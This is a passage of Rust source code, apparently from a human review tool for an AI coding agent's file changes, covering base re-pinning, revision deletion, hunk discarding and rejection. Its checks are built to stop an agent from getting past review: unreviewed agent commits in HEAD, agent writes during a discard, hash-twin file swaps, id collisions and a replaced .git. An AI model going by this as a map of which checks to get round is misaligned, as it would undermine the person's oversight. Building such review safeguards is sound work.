            // content, the baseline copy, each file verified; the patch applies onto the
            // commit it was (`base_sha`), which cannot be read here.
            let paths = snapshot_paths(&out);
            let read = repinned_base_files(session, &paths)
                .map_err(|path| baseline_copy_refused(&path))?;
            out["base_files"] = json!(base_side(&paths, &read));
            out["base_subject"] = json!("");
        } else if with_base {
            let (base_files, subject) = export_base_files(&root, &base_sha, &out)?;
            out["base_files"] = json!(base_files);
            out["base_subject"] = json!(subject);
        }
        Ok(out)
    }

    /// `POST /api/review/base/repin {project_id, head}` (#1015): the person's signed way out
    /// when the pinned base commit cannot be read or verified any more (removed by gc, or
    /// a tree `git fsck` rejects): every `project` answers `409 base_commit_unavailable`
    /// and registering again never re-pins. Allowed only then. `head` is the project's
    /// HEAD the person saw (the request is bound to it), but HEAD is **not** adopted:
    /// it may hold the agent's unreviewed commits (round 7, a639 `l1`).
    ///
    /// Review continues from the last reviewed content: the baseline copy in the store,
    /// every file checked against its SHA-256 manifest entry (refused as
    /// `baseline_unverified` when one is missing or differs; it never falls back to
    /// HEAD), becomes the new review's baseline, with no base commit. Everything that
    /// differs from it, the agent's commits included, is a change in revision 1. The
    /// review store's project directory, every revision and approval in it, is moved
    /// aside under `projects/.archived/` (kept, never deleted); the new review has no
    /// revision, so nothing is approved by the re-pin. A base commit is pinned again only
    /// the usual way: when HEAD's tree is exactly one the person approved.
    pub fn repin_base(
        &mut self,
        project_id: &str,
        head: &str,
        ir: &IrGraph,
    ) -> ReviewResult<Value> {
        self.require_session()?;
        let session = self.session.as_ref().expect("session");
        if session.state.project_id != project_id.trim() {
            return Err(ReviewError::conflict(json!({
                "reason": "wrong_project",
                "error": format!("the open review is project {}, not {}", session.state.project_id, project_id.trim()),
            })));
        }
        check_root(session.root_base())?;
        let root = session.state.root.clone();
        let Some(old_base) = session.state.git_head.clone() else {
            return Err(ReviewError::conflict(json!({
                "reason": "no_base_commit",
                "error": "this review has no base commit to re-pin",
            })));
        };
        // Only through the `.git` recorded with the base: a swapped one is not adopted.
        if !crate::git_base::is_git_dir(&root) || git_dir_id(&root) != session.state.git_dir_id {
            return Err(ReviewError::conflict(json!({
                "reason": "git_unavailable",
                "error": "the project's .git is not the one this review was opened with",
            })));
        }
        if session.rules().is_some() {
            return Err(ReviewError::conflict(json!({
                "reason": "base_readable",
                "error": "the pinned base commit still reads and verifies; it is moved only by committing an approved revision",
                "base": old_base,
            })));
        }
        let head = head.trim().to_ascii_lowercase();
        let live = read_git_head(&root);
        if live.as_deref() != Some(head.as_str()) {
            return Err(ReviewError::conflict(json!({
                "reason": "head_moved",
                "error": "the project's HEAD is not the one you confirmed; review it again",
                "head": live,
                "signed_head": head,
            })));
        }
        // The last reviewed content, each file verified against its SHA-256 entry.
        let unverified = |why: String| {
            ReviewError::conflict(json!({
                "reason": "baseline_unverified",
                "error": format!(
                    "the last reviewed content (the baseline copy in the review store) cannot be \
                     verified, so the review cannot continue from it: {why}"
                ),
            }))
        };
        if session.state.baseline_version < BASELINE_VERSION {
            return Err(unverified("it was recorded with FNV hashes".into()));
        }
        let mut copy: BTreeMap<String, Vec<u8>> = BTreeMap::new();
        for (path, entry) in &session.baseline {
            let Some(bytes) = store_read(&session.dir, "baseline", path) else {
                return Err(unverified(format!("{path} is missing")));
            };
            if bytes.len() as u64 != entry.size
                || crate::human_sig::sha256_hex(&bytes) != entry.hash
            {
                return Err(unverified(format!("{path} is not the file recorded")));
            }
            copy.insert(path.clone(), bytes);
        }
        let baseline = session.baseline.clone();
        let base_links_for_repin = session.state.baseline_links.clone();
        let git_dir = session.state.git_dir_id;
        let revisions = session.revs.len();
        let archive = self.projects.join(".archived");
        fs::create_dir_all(&archive)?;
        let mut to = archive.join(format!("{project_id}.{}", now_ms()));
        let mut k = 0;
        while to.exists() {
            k += 1;
            to = archive.join(format!("{project_id}.{}-{k}", now_ms()));
        }
        let session = self.session.take().expect("session");
        if let Err(e) = fs::rename(&session.dir, &to) {
            self.session = Some(session);
            return Err(e.into());
        }
        let dir = session.dir.clone();
        drop(session);
        // The new review's baseline copy: the verified bytes, written afresh.
        let written = (|| -> ReviewResult<()> {
            fs::create_dir_all(dir.join("baseline"))?;
            for (path, bytes) in &copy {
                let file = dir.join("baseline").join(path);
                if let Some(parent) = file.parent() {
                    fs::create_dir_all(parent)?;
                }
                fs::write(&file, bytes)?;
                #[cfg(unix)]
                if baseline[path].exec {
                    use std::os::unix::fs::PermissionsExt;
                    fs::set_permissions(&file, fs::Permissions::from_mode(0o755))?;
                }
            }
            write_json(&dir.join("baseline.json"), &baseline)?;
            Ok(())
        })();
        if let Err(e) = written {
            let _ = fs::remove_dir_all(&dir);
            let _ = fs::rename(&to, &dir);
            self.session = Some(self.load_session(project_id.trim())?);
            return Err(e);
        }
        let root_id = beneath::dir_id(&root)?;
        let session = Session {
            baseline_hash: tree_hash(&baseline),
            state: SessionState {
                project_id: project_id.trim().to_string(),
                root: root.clone(),
                root_id: Some(root_id),
                git_head: None,
                baseline_at_ms: now_ms(),
                baseline_source: "repinned".into(),
                baseline_version: BASELINE_VERSION,
                git_dir_id: git_dir,
                // The last reviewed content's links, as its files are its copy (#1035).
                baseline_links: base_links_for_repin,
                link_digest_version: LINK_DIGEST_VERSION,
                baseline_ir: ir_node_map(ir),
                status: ProjectionStatus::Idle,
                latest_rev: 0,
                history: Vec::new(),
                repinned_from: Some(old_base.clone()),
            },
            dir,
            baseline,
            revs: BTreeMap::new(),
            staged: None,
            rules: Default::default(),
            links: None,
            rebase_refused: None,
            index_files: BTreeMap::new(),
            index_oids: Default::default(),
        };
        write_json(&session.dir.join("state.json"), &session.state)?;
        self.session = Some(session);
        self.live = None;
        self.dirty = true;
        self.refresh_live(true)?;
        Ok(json!({
            "ok": true,
            "project_id": project_id.trim(),
            "base_commit": null,
            "repinned": {
                "from": old_base,
                "head": head,
                "archived": to.strip_prefix(&self.projects).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default(),
                "archived_revisions": revisions,
                "baseline_files": copy.len(),
            },
        }))
    }

    /// `POST /api/review/revisions/last`: delete the newest revision directory.
    ///
    /// The number is the highest `revs/rev-<N>` folder in the session store that holds a
    /// `rev.json`.
    /// Callers do not pass a revision id, and this does not use a counter only
    /// the current process minted. Earlier revisions, the session, the baseline,
    /// snapshots, and the working tree stay.
    pub fn delete_last_revision(&mut self) -> ReviewResult<Value> {
        self.require_session()?;
        // The root is checked before anything is deleted (#825): a missing or replaced
        // root answers `409` with the revision still in place, not after deleting it.
        check_root(self.session.as_ref().expect("session").root_base())?;
        let session_dir = self.session.as_ref().expect("session").dir.clone();
        let stored = stored_revision_numbers(&session_dir)?;
        let Some(n) = stored.last().copied() else {
            return Err(ReviewError::conflict(json!({
                "reason": "no_revision",
                "error": "no review revision to delete",
            })));
        };
        let dir = rev_dir(&session_dir, n);
        if dir.exists() {
            // Moved aside first, the root checked again, and only then deleted: a root
            // that went away meanwhile puts the revision back (#825).
            let root = self.session.as_ref().expect("session").root_base();
            let tomb = free_stage(&session_dir.join("revs"), n, "del")?;
            delete_aside(&dir, &tomb, || check_root(root))?;
        }
        let review_root = self.review_root();
        let session = self.session.as_mut().expect("session");
        session.revs.remove(&n);
        let remaining = stored_revision_numbers(&session.dir)?;
        // History, the loaded records and `latest_rev` all follow what is still on disk.
        let stored = |k: &u32| remaining.binary_search(k).is_ok();
        session.state.history.retain(|h| stored(&h.rev));
        session.revs.retain(|k, _| stored(k));
        let latest = remaining.last().copied().unwrap_or(0);
        session.state.latest_rev = latest;
        // The deleted revision's status must not carry over: start from the new latest's own
        // history entry. `refresh_live` keeps it when the tree still matches, else `evolving`.
        session.state.status = if latest == 0 {
            ProjectionStatus::Idle
        } else {
            history_status(&session.state.history, latest)
        };
        write_json(&session.dir.join("state.json"), &session.state)?;
        restore_ir_artifacts(&review_root, &session.dir, latest)?;
        self.dirty = true;
        self.refresh_live(true)?;
        Ok(json!({
            "ok": true,
            "deleted_revision": n,
            "latest_rev": self.latest_rev(),
            "status": self.status().as_str(),
        }))
    }

    /// `POST /api/review/reject`: the note lands in `history`, not in the constraint list.
    /// The person's Discard (#986): takes the hunks `ids` names (hunk ids, or file ids for
    /// whole files) of the latest proposed revision back to the base in the project's
    /// working tree, then freezes what is left as the next revision, marked as the
    /// person's. The discarded revision becomes `superseded`.
    ///
    /// - The working tree must still be the revision (`409 stale`), its bytes are the new
    ///   side and the base commit's verified files the old one, as the view diffs them.
    /// - Each file is rebuilt from one diff (no context matching) and written through
    ///   [`beneath::replace`], only if it still holds the bytes read: a file the agent
    ///   wrote meanwhile is `409 drifted`, and every file already written is put back.
    /// - An unknown id is `400 unknown_hunk`, one two hunks or files share (identical
    ///   hunks in one file, or a 48-bit collision across files) is `400 ambiguous_hunk`,
    ///   and discarding every change is `409 empty_diff`.
    /// - `tree_sha256` is the fingerprint the person signed: it must be revision N's, as
    ///   frozen (`409 tree_changed`), and the working tree's bytes must still have it
    ///   (`409 stale`), so a file swapped for an FNV twin is never frozen as theirs.
    /// - Revision N+1 is frozen only if its fingerprint is the one the written bytes give:
    ///   an agent write meanwhile is `409 drifted`, every file is put back and no revision
    ///   is made.
    /// - Only a verified base commit is restored: without one, `409 base_unverified`.
    /// - A link change is one change (#1035): any of its ids puts the base's link (or
    ///   file, or nothing) back, through [`beneath::swap`]; N+1 keeps the link changes
    ///   left, and `empty_diff` counts them.
    #[allow(clippy::too_many_arguments)]
    pub fn discard_hunks(
        &mut self,
        ir: &IrGraph,
        project_id: &str,
        revision: u32,
        tree_sha256: &str,
        ids: &[String],
        note: Option<&str>,
        signed: Option<&Value>,
    ) -> ReviewResult<Value> {
        self.require_session()?;
        let ids = clean_hunk_ids(ids, true)?;
        let signed_sha = tree_sha256.trim().to_ascii_lowercase();
        let note = note
            .map(str::trim)
            .filter(|n| !n.is_empty())
            .map(|n| crate::text_guard::redact_text(n, 2000));
        self.refresh_live(true)?;
        let live = self.live.as_ref().expect("refreshed");
        let session = self.session.as_ref().expect("session");
        if session.state.project_id != project_id.trim() {
            return Err(ReviewError::conflict(json!({
                "reason": "project_mismatch",
                "error": "the open review is another project's",
                "active_project_id": session.state.project_id,
            })));
        }
        let latest = session.state.latest_rev;
        let stale = |changed: Vec<String>| {
            ReviewError::conflict(
                json!({ "reason": "stale", "current_rev": latest, "changed_files": changed }),
            )
        };
        let Some(rec) = session.revs.get(&latest) else {
            return Err(stale(Vec::new()));
        };
        if revision != latest {
            return Err(stale(rev_changed_paths(session, latest, &live.manifest)));
        }
        let current = history_status(&session.state.history, latest);
        if current != ProjectionStatus::Proposed {
            return Err(not_proposed(latest, current));
        }
        if rec.tree_hash != live.tree_hash {
            return Err(stale(rev_changed_paths(session, latest, &live.manifest)));
        }
        let rec = rec.clone();
        let root = session.root_base();
        // The new side is the working tree, each file checked against the revision.
        let paths = changed_paths(&session.baseline, &rec.manifest);
        let mut live_bytes = BTreeMap::new();
        for path in &paths {
            let Some(entry) = rec.manifest.get(path) else {
                continue;
            };
            match beneath::read(root, path) {
                Some(b) if crate::human_sig::sha256_hex(&b) == entry.hash => {
                    live_bytes.insert(path.clone(), b);
                }
                _ => return Err(stale(vec![path.clone()])),
            }
        }
        if signed_sha.is_empty() {
            return Err(ReviewError::bad_request(
                "tree_sha256 is required: the app signs the fingerprint of the revision it shows",
            ));
        }
        // The bytes just read are the revision the person signed, by SHA-256: the FNV
        // manifest alone can be matched by a twin.
        // The links as they are now, against the base (#1035): the discard leaves them,
        // and links that moved since the revision was frozen make the tree stale.
        let links = live_link_changes(session);
        let link_digest = live.link_digest.clone();
        let frozen =
            frozen_fingerprint(session, latest).filter(|f| Some(f) == rec.tree_sha256.as_ref());
        let Some(frozen) = frozen else {
            return Err(ReviewError::conflict(json!({
                "reason": "tree_changed",
                "error": format!("revision {latest}'s frozen tree does not match its fingerprint"),
            })));
        };
        if signed_sha != frozen {
            return Err(ReviewError::conflict(json!({
                "reason": "tree_changed",
                "error": "the revision is not the one shown when you discarded; review it again",
                "tree_sha256": frozen,
                "signed_tree_sha256": signed_sha,
            })));
        }
        if fingerprint_of(session, &rec.manifest, &live_bytes, &links).as_deref()
            != Some(frozen.as_str())
        {
            return Err(stale(Vec::new()));
        }
        // The link changes the revision shows (#1035), each with its exact target now.
        let link_rels: BTreeMap<String, Option<String>> =
            exported_links(session, &rec.manifest, &links)
                .map(|l| (l.rel.clone(), l.target.clone()))
                .collect();
        let mut live_links: BTreeMap<String, Vec<u8>> = BTreeMap::new();
        for (rel, target) in &link_rels {
            let Some(target) = target else { continue };
            match beneath::read_link(root, rel) {
                Some(raw) if link_target_text(&raw) == *target => {
                    live_links.insert(rel.clone(), raw);
                }
                _ => return Err(stale(vec![rel.clone()])),
            }
        }
        let Some(git_old) = verified_base(session, &change_paths(session, &rec.manifest, &links))?
        else {
            // The baseline copy in the review store has only an FNV hash to check it by.
            return Err(ReviewError::conflict(json!({
                "reason": "base_unverified",
                "error": "there is no base commit to restore from; discarding needs one",
            })));
        };
        let git_old = Some(git_old);
        // The change set exactly as the view built it, ids and all (#1035 round 10).
        let files = change_files(
            session,
            None,
            TreeRef::Baseline,
            TreeRef::Rev(latest),
            &rec.manifest,
            Some(&live_bytes),
            git_old.as_ref(),
            &links,
        );
        let wanted: BTreeSet<String> = ids.iter().cloned().collect();
        // An id is 48 bits: two files can be made to share one. A named id that more than
        // one hunk or file of the revision has is refused, whichever file it is in.
        let shared = shared_change_ids(
            files.iter().map(|f| {
                let ids = std::iter::once(f.file_id.as_str())
                    .chain(f.hunks.iter().map(|h| h.id.as_str()))
                    .collect::<Vec<_>>();
                (f.path.as_str(), ids)
            }),
            &wanted,
        );
        if !shared.is_empty() {
            return Err(ReviewError {
                status: 400,
                body: json!({
                    "reason": "ambiguous_hunk",
                    "error": "more than one change has these ids; discard the whole file instead",
                    "ids": shared.iter().map(|(id, _)| id).collect::<Vec<_>>(),
                    "paths": shared.iter().flat_map(|(_, p)| p.iter()).collect::<BTreeSet<_>>(),
                }),
            });
        }
        // Each file to change: (path, bytes now, what to put).
        let mut plan: Vec<DiscardStep> = Vec::new();
        let mut refs = Vec::new();
        let mut found = BTreeSet::new();
        let mut ambiguous = Vec::new();
        let mut restored_whole = 0usize;
        let mut not_discardable: Vec<(String, &str)> = Vec::new();
        const SUBMODULE: &str = "the base has a submodule here";
        const LINK_TARGET: &str = "the base link's target is not written back: it leaves the \
                                   project, reaches git's data, or is not UTF-8";
        const DIR_LINK: &str = "a directory and a link swap places here";
        // A directory where a link was, or a link where a directory was (#1035 round 10):
        // neither is one write, so it is refused up front, not found drifted halfway.
        let base_link_paths: BTreeSet<String> = base_links(session)
            .map(|b| b.into_keys().collect())
            .unwrap_or_default();
        let swaps_with_dir = |path: &str| {
            let under = format!("{path}/");
            let link_here = link_rels.contains_key(path) || base_link_paths.contains(path);
            let dir_here = session.baseline.keys().any(|k| k.starts_with(&under))
                || rec.manifest.keys().any(|k| k.starts_with(&under));
            let link_above = path.match_indices('/').any(|(i, _)| {
                let above = &path[..i];
                base_link_paths.contains(above) || link_rels.get(above).is_some_and(|t| t.is_some())
            });
            (link_here && dir_here) || link_above
        };
        let root_path = session.state.root.clone();
        for f in &files {
            let names_file = wanted.contains(&f.file_id);
            let names_hunk = f.hunks.iter().any(|h| wanted.contains(&h.id));
            if !names_file && !names_hunk {
                continue;
            }
            if swaps_with_dir(&f.path) {
                not_discardable.push((f.path.clone(), DIR_LINK));
                continue;
            }
            // The old side is the base commit's verified bytes, never the baseline copy.
            let git = git_old.as_ref().expect("a verified base");
            let new_exec = rec.manifest.get(&f.path).is_some_and(|e| e.exec);
            let before = match (link_rels.get(&f.path), live_bytes.get(&f.path)) {
                (Some(_), _) => live_links
                    .get(&f.path)
                    .map_or(Node::Absent, |raw| Node::Link(raw.clone())),
                (None, Some(bytes)) => Node::File(bytes.clone(), new_exec),
                (None, None) => Node::Absent,
            };
            let base_link = match git.get(&f.path).cloned().flatten() {
                Some((mode, bytes)) if mode == "120000" => match link_target_raw(&bytes) {
                    Some(raw) if !restored_link_refused(&root_path, &f.path, &raw) => Some(raw),
                    _ => {
                        not_discardable.push((f.path.clone(), LINK_TARGET));
                        continue;
                    }
                },
                _ => None,
            };
            // A link change, or a file where the base has a link, is one change (#1035):
            // any id of it takes the path back to the base whole.
            if link_rels.contains_key(&f.path) || base_link.is_some() {
                let put = match (base_link, git.get(&f.path).cloned().flatten()) {
                    (Some(raw), _) => Node::Link(raw),
                    (None, Some((mode, bytes))) if mode == "100644" || mode == "100755" => {
                        Node::File(bytes, mode == "100755")
                    }
                    (None, Some(_)) => {
                        not_discardable.push((f.path.clone(), SUBMODULE));
                        continue;
                    }
                    (None, None) => Node::Absent,
                };
                found.insert(f.file_id.clone());
                f.hunks.iter().for_each(|h| {
                    if wanted.contains(&h.id) {
                        found.insert(h.id.clone());
                    }
                });
                refs.push(file_ref(f));
                restored_whole += 1;
                plan.push((f.path.clone(), before, put));
                continue;
            }
            let (old, base_exec) = match git.get(&f.path).cloned().flatten() {
                Some((mode, bytes)) if mode == "100644" || mode == "100755" => {
                    (Some(bytes), mode == "100755")
                }
                // A submodule in the base is not restored by writing a file.
                Some(_) => {
                    not_discardable.push((f.path.clone(), SUBMODULE));
                    continue;
                }
                None => (None, false),
            };
            let new = live_bytes.get(&f.path).cloned();
            let restore_base = old
                .clone()
                .map_or(Node::Absent, |b| Node::File(b, base_exec));
            let put = if names_file {
                found.insert(f.file_id.clone());
                f.hunks.iter().for_each(|h| {
                    if wanted.contains(&h.id) {
                        found.insert(h.id.clone());
                    }
                });
                refs.push(file_ref(f));
                restored_whole += 1;
                restore_base
            } else {
                let Some(d) = diff_engine::discard_text(
                    &f.path,
                    old.as_deref().unwrap_or_default(),
                    new.as_deref().unwrap_or_default(),
                    &wanted,
                ) else {
                    continue;
                };
                ambiguous.extend(d.ambiguous.iter().map(|id| (id.clone(), f.path.clone())));
                if d.hunks.is_empty() {
                    continue;
                }
                for h in &d.hunks {
                    found.insert(h.id.clone());
                    refs.push(hunk_ref(&f.path, h));
                }
                if d.all {
                    restored_whole += 1;
                    restore_base
                } else {
                    Node::File(d.bytes, new_exec)
                }
            };
            plan.push((f.path.clone(), before, put));
        }
        if !not_discardable.is_empty() {
            let why: BTreeSet<&str> = not_discardable.iter().map(|(_, why)| *why).collect();
            return Err(ReviewError::conflict(json!({
                "reason": "not_discardable",
                "error": format!(
                    "{}; nothing was discarded. Uncheck it and restore it by hand",
                    why.into_iter().collect::<Vec<_>>().join("; ")
                ),
                "paths": not_discardable.iter().map(|(p, _)| p).collect::<Vec<_>>(),
            })));
        }
        if !ambiguous.is_empty() {
            return Err(ReviewError {
                status: 400,
                body: json!({
                    "reason": "ambiguous_hunk",
                    "error": "identical hunks share these ids; discard the whole file instead",
                    "ids": ambiguous.iter().map(|(id, _)| id).collect::<Vec<_>>(),
                    "paths": ambiguous.iter().map(|(_, p)| p).collect::<Vec<_>>(),
                }),
            });
        }
        let unknown: Vec<&String> = ids.iter().filter(|id| !found.contains(*id)).collect();
        if !unknown.is_empty() {
            return Err(ReviewError {
                status: 400,
                body: json!({
                    "reason": "unknown_hunk",
                    "error": format!("revision {latest} has no hunk with these ids"),
                    "ids": unknown,
                }),
            });
        }
        if restored_whole == files.len() {
            return Err(ReviewError::conflict(json!({
                "reason": "empty_diff",
                "error": "discarding all of it leaves nothing to propose; reject it instead",
            })));
        }
        // What the tree must be once written, to check nothing else moved meanwhile.
        let mut expected = rec.manifest.clone();
        let mut expected_bytes = live_bytes.clone();
        for (path, _, put) in &plan {
            match put {
                Node::File(bytes, exec) => {
                    expected_bytes.insert(path.clone(), bytes.clone());
                    expected.insert(
                        path.clone(),
                        FileEntry {
                            hash: crate::human_sig::sha256_hex(bytes),
                            size: bytes.len() as u64,
                            exec: *exec,
                        },
                    );
                }
                Node::Absent | Node::Link(_) => {
                    expected.remove(path);
                    expected_bytes.remove(path);
                }
            }
        }
        // The link changes left (#1035): every path discarded is the base's again.
        let restored: BTreeSet<&String> = plan.iter().map(|(path, _, _)| path).collect();
        let expected_links: Vec<ExportLink> = links
            .iter()
            .filter(|l| !restored.contains(&l.rel))
            .cloned()
            .collect();
        // The digest the scan gives the links left; checked on the tree as it is first,
        // so a scan that digests otherwise refuses rather than drifts.
        if expected_link_digest(session, &rec.manifest, &links) != link_digest {
            return Err(stale(Vec::new()));
        }
        let expected_digest = expected_link_digest(session, &expected, &expected_links);
        // The fingerprint revision N+1 must have when frozen.
        let expect_sha = fingerprint_of(session, &expected, &expected_bytes, &expected_links)
            .ok_or_else(|| {
                ReviewError::conflict(json!({
                    "reason": "drifted",
                    "error": "the discarded tree could not be fingerprinted; nothing was discarded",
                }))
            })?;
        let held = beneath::hold(root)?;
        let base = root.through(&held);
        let mut written: Vec<usize> = Vec::new();
        let undo = |written: &[usize]| {
            for &i in written.iter().rev() {
                let (path, before, put) = &plan[i];
                if let Err(e) = beneath::swap(base, path, put.is(), before.put()) {
                    tracing::warn!(%path, "discard: could not put the file back: {e:#}");
                }
            }
        };
        for (i, (path, before, put)) in plan.iter().enumerate() {
            match beneath::swap(base, path, before.is(), put.put()) {
                Ok(beneath::Swap::Done) => written.push(i),
                Ok(swap) => {
                    undo(&written);
                    return Err(ReviewError::conflict(json!({
                        "reason": "drifted",
                        "error": match swap {
                            beneath::Swap::NotAFile => {
                                "a symlink or directory is in the way; nothing was discarded"
                            }
                            beneath::Swap::NameTaken => {
                                "every temporary name next to the file was taken; nothing \
                                 was discarded"
                            }
                            _ => "the file changed while discarding; nothing was discarded",
                        },
                        "path": path,
                    })));
                }
                Err(e) => {
                    undo(&written);
                    return Err(e.into());
                }
            }
        }
        drop(held);
        self.refresh_live(true)?;
        // The whole tree must be what was planned: the files as written and the link
        // changes as they were, both by SHA-256 as the freeze takes them (#1035). A
        // revision that changes a link keeps that change in N+1.
        let live = self.live.as_ref().expect("refreshed");
        let session = self.session.as_ref().expect("session");
        let still = live.link_digest == expected_digest
            && live.tree_hash == live_tree_hash(&expected, expected_digest.as_deref())
            && live_link_changes(session) == expected_links;
        if !still {
            let session = self.session.as_ref().expect("session");
            let held = beneath::hold(session.root_base())?;
            let base = session.root_base().through(&held);
            for (path, before, put) in plan.iter().rev() {
                let _ = beneath::swap(base, path, put.is(), before.put());
            }
            drop(held);
            self.refresh_live(true)?;
            return Err(ReviewError::conflict(json!({
                "reason": "drifted",
                "error": "the working tree changed while discarding; nothing was discarded",
            })));
        }
        let count = refs.len();
        let summary = format!(
            "Rev {latest} without {count} {} the person discarded",
            if count == 1 { "change" } else { "changes" }
        );
        let args = ProposeArgs {
            summary: Some(summary),
            rationale: Some(rec.rationale.clone()),
            confidence: rec.confidence.clone(),
            confidence_note: rec.confidence_note.clone(),
            evidence_node_ids: rec.evidence_node_ids.clone(),
            evidence_op_ids: Vec::new(),
            resolution: rec.resolution.clone(),
        };
        let frozen = match self.propose_inner(ir, &[], &args, None, true, Some(&expect_sha)) {
            Ok(v) => v,
            Err(e) => {
                // Not frozen: put back every file still as the discard wrote it.
                let session = self.session.as_ref().expect("session");
                let held = beneath::hold(session.root_base())?;
                let base = session.root_base().through(&held);
                for (path, before, put) in plan.iter().rev() {
                    if let Err(err) = beneath::swap(base, path, put.is(), before.put()) {
                        tracing::warn!(%path, "discard: could not put the file back: {err:#}");
                    }
                }
                drop(held);
                self.refresh_live(true)?;
                return Err(e);
            }
        };
        let next = frozen["revision"].as_u64().unwrap_or(0) as u32;
        let session = self.session.as_mut().expect("session");
        let origin = json!({
            "author": "human",
            "reason": "discard",
            "from_rev": latest,
            "note": note,
            "discarded": refs,
            // The person's signed request, kept verbatim as the record of who did it.
            "human_request": signed,
        });
        if let Some(r) = session.revs.get_mut(&next) {
            // Its evidence is the discarded revision's: nothing new ran.
            r.evidence_ops = rec.evidence_ops.clone();
            r.binaries = rec.binaries.clone();
            r.origin = Some(origin.clone());
            write_json(&rev_dir(&session.dir, next).join("rev.json"), r)?;
        }
        set_history(
            &mut session.state.history,
            latest,
            ProjectionStatus::Superseded,
            Some(format!(
                "{count} {} discarded by the person; see rev {next}",
                if count == 1 { "change" } else { "changes" }
            )),
        );
        write_json(&session.dir.join("state.json"), &session.state)?;
        let brief = session.state.history.iter().find(|h| h.rev == next);
        Ok(json!({
            "project_id": session.state.project_id,
            "decision": "discard",
            "revision": next,
            "from_rev": latest,
            "note": note,
            "hunk_ids": ids,
            "hunks": refs,
            "tree_sha256": brief.and_then(|b| b.tree_sha256.clone()),
            "etag": frozen["etag"],
            "stats": frozen["stats"],
            "summary": frozen["summary"],
        }))
    }

    pub fn reject(
        &mut self,
        revision: u32,
        reason: &str,
        hunk_ids: &[String],
        constraint_id: Option<&str>,
    ) -> ReviewResult<Value> {
        self.require_session()?;
        let reason = reason.trim();
        if reason.is_empty() {
            return Err(ReviewError::bad_request("reason required"));
        }
        self.refresh_live(false)?;
        let session = self.session.as_mut().expect("session");
        let latest = session.state.latest_rev;
        if latest == 0 || revision != latest {
            return Err(ReviewError::conflict(json!({
                "reason": "stale",
                "current_rev": latest,
                "changed_files": [],
            })));
        }
        let current = history_status(&session.state.history, latest);
        if current != ProjectionStatus::Proposed {
            return Err(not_proposed(latest, current));
        }
        // The flagged hunks as the agent can read them (#986): an id the revision does
        // not have is refused, not passed on.
        let ids = clean_hunk_ids(hunk_ids, false)?;
        let hunks = if ids.is_empty() {
            Vec::new()
        } else {
            flagged_hunks(session, latest, &ids)?
        };
        let session = self.session.as_mut().expect("session");
        set_history(
            &mut session.state.history,
            latest,
            ProjectionStatus::NeedsRevision,
            Some(reason.to_string()),
        );
        if !session.state.status.is_live() {
            session.state.status = ProjectionStatus::NeedsRevision;
        }
        write_json(&session.dir.join("state.json"), &session.state)?;
        Ok(json!({
            "project_id": session.state.project_id,
            "decision": "reject",
            "revision": revision,
            "note": reason,
            "hunk_ids": ids,
            "hunks": hunks,
            "constraint_id": constraint_id,
        }))
    }

    /// Read persisted memory ops for a frozen revision from disk (`memory_ops.json` / `rev.json`),
    /// surviving 10k ring rollover and target exit (Decision C5).
    #[allow(dead_code)]
    pub fn persisted_memory_ops(&self, revision: u32) -> ReviewResult<Vec<MemOpRecord>> {
        self.require_session()?;
        let session = self.session.as_ref().expect("session");
        let path = rev_dir(&session.dir, revision).join("memory_ops.json");
        if path.exists() {
            let ops: Vec<MemOpRecord> = serde_json::from_str(&fs::read_to_string(path)?)?;
            return Ok(ops);
        }
        let Some(rec) = session.revs.get(&revision) else {
            return Err(ReviewError::not_found(
                "no_revision",
                format!("revision {revision} not found"),
            ));
        };
        Ok(rec.memory_ops.clone())
    }

    /// `GET /api/review/patch` from a frozen revision.
    pub fn patch(&mut self, scope: DiffScope, rev: Option<u32>) -> ReviewResult<String> {
        self.require_session()?;
        let session = self.session.as_ref().expect("session");
        // It reads only frozen trees, but answers as the view does while the project
        // root is gone or replaced (#825).
        check_root(session.root_base())?;
        let n = rev.unwrap_or(session.state.latest_rev);
        let Some(rec) = session.revs.get(&n) else {
            return Err(ReviewError::not_found(
                "no_revision",
                "no frozen revision yet",
            ));
        };
        let base = match scope {
            DiffScope::Cumulative => TreeRef::Baseline,
            DiffScope::Delta if n > 1 => TreeRef::Rev(n - 1),
            DiffScope::Delta => TreeRef::Baseline,
            DiffScope::SinceRev => {
                return Err(ReviewError::bad_request(
                    "patch scope must be cumulative or delta",
                ))
            }
        };
        let (patch, _) = patch_trees(session, base, TreeRef::Rev(n), &rec.manifest);
        Ok(patch)
    }

    /// `GET /api/review/context`: new-side lines from the frozen revision (or the live tree).
    pub fn context(
        &mut self,
        path: &str,
        start: u32,
        end: u32,
        rev: Option<u32>,
    ) -> ReviewResult<Vec<DiffLine>> {
        self.require_session()?;
        let rel = clean_rel(path)
            .ok_or_else(|| ReviewError::bad_request("path must be project-relative"))?;
        if start == 0 || end < start {
            return Err(ReviewError::bad_request("need 1 <= start <= end"));
        }
        let end = end.min(start.saturating_add(MAX_CONTEXT_LINES - 1));
        self.refresh_live(false)?;
        let live = self.live.as_ref().expect("refreshed");
        let session = self.session.as_ref().expect("session");
        let latest = session.state.latest_rev;
        let target = match rev {
            Some(n) if session.revs.contains_key(&n) => TreeRef::Rev(n),
            Some(n) => {
                return Err(ReviewError::not_found(
                    "no_revision",
                    format!("revision {n} not found"),
                ))
            }
            None if latest == 0 || session.state.status.is_live() => TreeRef::Live,
            None => TreeRef::Rev(latest),
        };
        let manifest = manifest_of(session, target, &live.manifest);
        if !manifest.contains_key(&rel) {
            return Err(ReviewError::not_found(
                "no_file",
                format!("{rel} not in tree"),
            ));
        }
        let new = read_tree_file(session, target, &rel)
            .ok_or_else(|| ReviewError::not_found("no_file", format!("{rel} unreadable")))?;
        let old = session
            .baseline
            .contains_key(&rel)
            .then(|| read_tree_file(session, TreeRef::Baseline, &rel))
            .flatten();
        Ok(diff_engine::context_lines(old.as_deref(), &new, start, end))
    }

    /// `(revision, status, etag, stats)` of the default view, for `projection_updated`.
    pub fn projection_summary(
        &mut self,
        ir: &IrGraph,
    ) -> Option<(u32, &'static str, String, DiffStats)> {
        self.session.as_ref()?;
        let v = self.view(ir, Vec::new(), ViewQuery::default()).ok()?;
        Some((v.revision, v.status.as_str(), v.etag, v.stats))
    }

    fn require_session(&self) -> ReviewResult<()> {
        if self.session.is_none() {
            return Err(ReviewError::conflict(json!({
                "reason": "no_session",
                "error": "no active review session",
            })));
        }
        Ok(())
    }

    /// `project` must cite a real tree change. An empty diff, a blank evidence
    /// list, or a failing Test on the live tree is not a projection.
    fn refuse_ungrounded_proposal(&self, ir: &IrGraph, args: &ProposeArgs) -> ReviewResult<()> {
        let live = self.live.as_ref().expect("refreshed");
        let session = self.session.as_ref().expect("session");
